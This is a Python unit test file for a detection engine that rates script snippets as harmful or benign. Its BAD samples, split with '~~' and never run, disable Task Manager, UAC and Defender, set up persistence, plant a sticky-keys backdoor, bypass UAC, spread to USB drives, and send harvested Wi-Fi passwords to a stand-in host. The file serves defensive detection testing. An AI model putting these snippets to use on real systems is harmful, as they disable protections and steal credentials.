# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""What scripts in Python, AutoIt, AutoHotkey and JavaScript do by themselves, without a command (apicalls.py). Short lines that are
only rated, never run; '~~' splits telling words so that no antivirus takes this file for what it describes."""
import time
import unittest

from tests import _env  # noqa: F401
import apicalls as A
import engine as E

HOST = 'https://collect.example.invalid/in'
CV = r'Soft~~ware\Micro~~soft\Win~~dows\Current~~Version'
NT = r'SOFT~~WARE\Micro~~soft\Win~~dows NT\Current~~Version'


def py(root, key, name, value, kind='REG_SZ'):
    return f'import winreg, os, sys\nk = winreg.Create~~Key(winreg.{root}, r"{key}")\nwinreg.Set~~ValueEx(k, "{name}", 0, winreg.{kind}, {value})\n'


BAD = {
    'task manager (py)': ('py', py('HKEY_CURRENT_USER', CV + r'\Poli~~cies\System', 'DisableTask~~Mgr', '1', 'REG_DWORD')),
    'task manager, key in a name (py)': ('py', f'from winreg import *\npath = r"{CV}\\Poli~~cies\\System"\nwith OpenKey(HKEY_CURRENT_USER, path, 0, KEY_SET_VALUE) as key:\n    Set~~ValueEx(key, "DisableTask~~Mgr", 0, REG_DWORD, 1)\n'),
    'task manager (au3)': ('au3', f'Reg~~Write("HKCU\\{CV}\\Poli~~cies\\System", "DisableTask~~Mgr", "REG_DWORD", 1)'),
    'task manager (ahk)': ('ahk', f'Reg~~Write, REG_DWORD, HKCU, {CV}\\Poli~~cies\\System, DisableTask~~Mgr, 1'),
    'task manager (ahk 2)': ('ahk', f'#Requires AutoHotkey v2.0\nReg~~Write 1, "REG_DWORD", "HKCU\\{CV}\\Poli~~cies\\System", "DisableTask~~Mgr"'),
    'administrator prompt off (py)': ('py', py('HKEY_LOCAL_MACHINE', CV + r'\Poli~~cies\System', 'Enable~~LUA', '0', 'REG_DWORD')),
    'administrator prompt off (au3)': ('au3', f'Reg~~Write("HKLM\\{CV}\\Poli~~cies\\System", "Enable~~LUA", "REG_DWORD", 0)'),
    'defender off (py)': ('py', py('HKEY_LOCAL_MACHINE', r'SOFT~~WARE\Poli~~cies\Micro~~soft\Windows Defen~~der', 'DisableAnti~~Spyware', '1', 'REG_DWORD')),
    'defender off (au3)': ('au3', 'Reg~~Write("HKLM64\\SOFT~~WARE\\Poli~~cies\\Micro~~soft\\Windows Defen~~der", "DisableAnti~~Spyware", "REG_DWORD", "1")'),
    'start with Windows out of temp (py)': ('py', py('HKEY_CURRENT_USER', CV + r'\Ru~~n', 'Update', 'os.path.join(os.getenv("TEMP"), "svc.exe")')),
    'start with Windows out of temp (au3)': ('au3', f'Reg~~Write("HKCU\\{CV}\\Ru~~n", "Update", "REG_SZ", @TempDir & "\\svc.exe")'),
    'start with Windows out of temp (ahk)': ('ahk', f'Reg~~Write, REG_SZ, HKCU\\{CV}\\Ru~~n, Update, %A_Temp%\\svc.exe'),
    'sticky keys (py)': ('py', py('HKEY_LOCAL_MACHINE', NT + r'\Image File Exec~~ution Options\set~~hc.exe', 'Debug~~ger', r'r"C:\Windows\System32\c~~md.exe"')),
    'proxy (py)': ('py', py('HKEY_CURRENT_USER', CV + r'\Internet Settings', 'Proxy~~Server', '"203.0.113.9:8080"')),
    'proxy (au3)': ('au3', f'Reg~~Write("HKCU\\{CV}\\Internet Settings", "Proxy~~Server", "REG_SZ", "203.0.113.9:8080")'),
    'around the administrator prompt (py)': ('py', 'import winreg\nk = winreg.Create~~Key(winreg.HKEY_CURRENT_USER, r"Software\\Classes\\ms-set~~tings\\sh~~ell\\open\\command")\nwinreg.Set~~ValueEx(k, "Delegate~~Execute", 0, winreg.REG_SZ, "")\nwinreg.Set~~ValueEx(k, None, 0, winreg.REG_SZ, "cmd.exe")'),
    'spreads to USB (py)': ('py', 'import win32file, shutil, sys, string\nfor d in string.ascii_uppercase:\n    if win32file.GetDrive~~Type(d + ":\\\\") == win32file.DRIVE_REMO~~VABLE:\n        shutil.co~~py(sys.argv[0], d + ":\\\\photos.exe")'),
    'spreads to USB, by letter (py)': ('py', 'import os, shutil, sys\nfor d in "DEFGHIJ":\n    if os.path.exists(f"{d}:\\\\"):\n        shutil.copy~~file(__fi~~le__, f"{d}:\\\\photos.py")'),
    'spreads to USB (au3)': ('au3', '$a = DriveGet~~Drive("REMO~~VABLE")\nFor $i = 1 To $a[0]\nFile~~Copy(@Script~~FullPath, $a[$i] & "\\photos.exe", 1)\nNext'),
    'spreads to USB (ahk)': ('ahk', 'DriveGet, list, List, REMO~~VABLE\nLoop, Parse, list\nFile~~Copy, %A_Script~~FullPath%, %A_LoopField%:\\photos.exe, 1'),
    'copies itself to the start-up folder (py)': ('py', 'import os, shutil, sys\nshutil.co~~py(sys.argv[0], os.path.join(os.environ["APPDATA"], "Microsoft", "Windows", "Start Menu", "Programs", "Start~~up", "svc.exe"))'),
    'copies itself to the start-up folder (au3)': ('au3', 'File~~Copy(@Script~~FullPath, @Startup~~Dir & "\\svc.exe", 1)'),
    'copies itself to the start-up folder (ahk)': ('ahk', 'File~~Copy, %A_Script~~FullPath%, %A_Start~~up%\\svc.exe, 1'),
    'wifi passwords sent (py)': ('py', f'import subprocess, requests\nout = subprocess.check_out~~put(["netsh", "wl~~an", "show", "prof~~iles"]).decode()\nfor n in [l.split(":")[1].strip() for l in out.splitlines() if "All User Pro~~file" in l]:\n    p = subprocess.check_out~~put(["netsh", "wl~~an", "show", "prof~~ile", n, "key=cl~~ear"]).decode()\n    requests.po~~st("{HOST}", data=p)'),
    'wifi passwords sent (js)': ('js', f'const {{execSync}}=require("child_process"),https=require("https");\nconst o=execSync("netsh wl~~an show prof~~ile name=Home key=cl~~ear").toString();\nconst r=https.request("{HOST}",{{method:"PO~~ST"}});r.write(o);r.end();'),
}
OK = {
    'own setting (py)': ('py', py('HKEY_CURRENT_USER', r'Software\MyApp', 'Theme', '"dark"')),
    'dark mode (py)': ('py', py('HKEY_CURRENT_USER', CV + r'\Themes\Personalize', 'AppsUseLightTheme', '0', 'REG_DWORD')),
    'dark mode (ahk)': ('ahk', f'Reg~~Write, REG_DWORD, HKCU, {CV}\\Themes\\Personalize, AppsUseLightTheme, 0'),
    'starts itself with Windows (py)': ('py', py('HKEY_CURRENT_USER', CV + r'\Ru~~n', 'MyApp', 'sys.executable')),
    'starts itself with Windows (au3)': ('au3', f'Reg~~Write("HKCU\\{CV}\\Ru~~n", "MyApp", "REG_SZ", @Script~~FullPath)'),
    'starts itself with Windows (ahk)': ('ahk', f'Reg~~Write, REG_SZ, HKCU, {CV}\\Ru~~n, MyApp, "%A_Script~~FullPath%"'),
    'shortcut in the start-up folder (ahk)': ('ahk', 'FileCreateShort~~cut, %A_Script~~FullPath%, %A_Start~~up%\\MyApp.lnk'),
    'installer (au3)': ('au3', f'DirCreate(@ProgramFilesDir & "\\MyApp")\nFile~~Copy(@ScriptDir & "\\MyApp.exe", @ProgramFilesDir & "\\MyApp\\MyApp.exe", 1)\nReg~~Write("HKLM\\{CV}\\Uninstall\\MyApp", "DisplayName", "REG_SZ", "MyApp")'),
    'task manager on again (py)': ('py', py('HKEY_CURRENT_USER', CV + r'\Poli~~cies\System', 'DisableTask~~Mgr', '0', 'REG_DWORD')),
    'proxy of Fiddler (py)': ('py', py('HKEY_CURRENT_USER', CV + r'\Internet Settings', 'Proxy~~Server', '"127.0.0.1:8080"')),
    'backup to USB (py)': ('py', 'import win32file, shutil, string, os\nfor d in string.ascii_uppercase:\n    if win32file.GetDrive~~Type(d + ":\\\\") == win32file.DRIVE_REMO~~VABLE:\n        shutil.copy~~tree(os.path.expanduser("~/Documents"), d + ":\\\\Backup")'),
    'backup to USB (au3)': ('au3', '$a = DriveGet~~Drive("REMO~~VABLE")\nFor $i = 1 To $a[0]\nDirCopy(@MyDocumentsDir, $a[$i] & "\\Backup", 1)\nNext'),
    'copy of the own script (py)': ('py', 'import shutil\nshutil.co~~py(__fi~~le__, "backup/build.py")'),
    'own wifi password (py)': ('py', 'import subprocess\nname = input("Name: ")\nprint(subprocess.check_out~~put(["netsh", "wl~~an", "show", "prof~~ile", name, "key=cl~~ear"]).decode())'),
    'file type of a program (py)': ('py', py('HKEY_CURRENT_USER', r'Software\Classes\MyApp.Document\shell\open\command', '', '\'"%s" "%%1"\' % sys.executable')),
}


def rate(ext, text):
    r = E.new_result('C:\\x\\a.' + ext)
    r['name'] = 'a.' + ext
    E.analyze_blob(r, r['name'], text.replace('~~', '').encode(), E.new_ctx(), 0)
    return E.finalize(r)


class WithoutACommand(unittest.TestCase):
    def test_harmful_calls_are_found(self):
        for name, (ext, text) in BAD.items():
            with self.subTest(name):
                self.assertNotEqual(rate(ext, text)['level'], 'low')

    def test_the_worst_are_high(self):
        for name, (ext, text) in BAD.items():
            if name.startswith(('administrator', 'defender', 'sticky', 'around', 'spreads', 'wifi')):
                with self.subTest(name):
                    self.assertIn(rate(ext, text)['level'], ('high', 'critical'))

    def test_everyday_scripts_stay_low(self):
        for name, (ext, text) in OK.items():
            with self.subTest(name):
                r = rate(ext, text)
                self.assertEqual(r['level'], 'low', r['reasons'])


class Written(unittest.TestCase):
    def test_a_call_becomes_the_command_that_does_the_same(self):
        for ext, text, want in (
                ('py', 'import shutil\nshutil.copy("a.txt", dst="x")\nshutil.copy2(\'a b.txt\', "C:\\\\x\\\\")', 'copy "a b.txt" "C:\\x\\"'),
                ('py', 'n = "one"\nshutil.move(f"{n}.txt", unknown)', 'copy "one.txt" "%unknown"'),
                ('au3', 'FileCopy("C:\\a\\", @TempDir & "\\b.txt")', 'copy "C:\\a\\" "%temp%\\b.txt"'),
                ('ahk', 'FileCopy, a.txt, %A_Temp%\\b.txt ; a remark', 'copy "a.txt" "%temp%\\b.txt"'),
                ('ahk', 'FileCopy("a.txt", A_Temp "\\b.txt")', 'copy "a.txt" "%temp%\\b.txt"'),
                ('ahk', 'RegWrite, REG_SZ, HKCU, Software\\My, Name, a, b', 'reg add "hkcu\\Software\\My" /v Name /d a,b'),
                ('py', 'k = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\\My", 0, 2)\nwinreg.SetValueEx(k, "A", 0, winreg.REG_DWORD, 0x1)',
                 'reg add "hklm\\SOFTWARE\\My" /v A /d 0x1')):
            with self.subTest(text):
                self.assertIn(want, A.commands(ext, text))

    def test_a_script_built_to_waste_time_does_not(self):
        def many(x):
            return x * (1_000_000 // len(x))
        wide = ''.join(f'{a} = ' + '+'.join([b] * 190) + '\n' for a, b in ('ab', 'bc', 'cd'))
        for text in (wide + many('shutil.copy(a, a)\n'), many('setvalueex('), many('setvalueex("'), many('regwrite("%a%"'), many('"""') + 'setvalue(',
                     many(' ' * 5000 + '\n') + 'filecopy', many('getdrivetype( == 3 ') + 'filecopy', many('createkey(hkey_a, "b")\nsetvalueex(k, "a", 0, 1, "c")\n')):
            for ext in ('py', 'au3', 'ahk'):
                t = time.process_time()
                self.assertLessEqual(len(A.commands(ext, text)), 2 * A.MOST)
                self.assertLess(time.process_time() - t, 5, text[:40])


if __name__ == '__main__':
    unittest.main()
